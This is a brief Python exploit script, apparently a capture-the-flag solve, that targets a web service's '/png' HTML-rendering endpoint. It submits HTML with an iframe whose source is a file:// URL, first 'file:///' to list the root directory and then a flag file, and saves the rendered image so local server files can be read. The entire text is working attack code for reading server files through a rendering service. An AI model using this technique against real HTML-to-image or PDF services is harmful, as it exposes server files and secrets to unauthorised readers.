import sys, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
target = sys.argv[2] if len(sys.argv) > 2 else 'file:///'   # step1: file:///  step2: file:///flag-XXXXXXXX.txt
html = f'<body style="margin:0"><iframe src="{target}" style="width:1000px;height:700px;border:0"></iframe></body>'
data = urllib.parse.urlencode({'html': html}).encode()
out = 'out_step.png'
open(out, 'wb').write(urllib.request.urlopen(urllib.request.Request(base + '/png', data=data)).read())
print('saved', out, '- view the PNG; step2: rerun with file:///flag-<hash>.txt (rate limit 4/min)', file=sys.stderr)
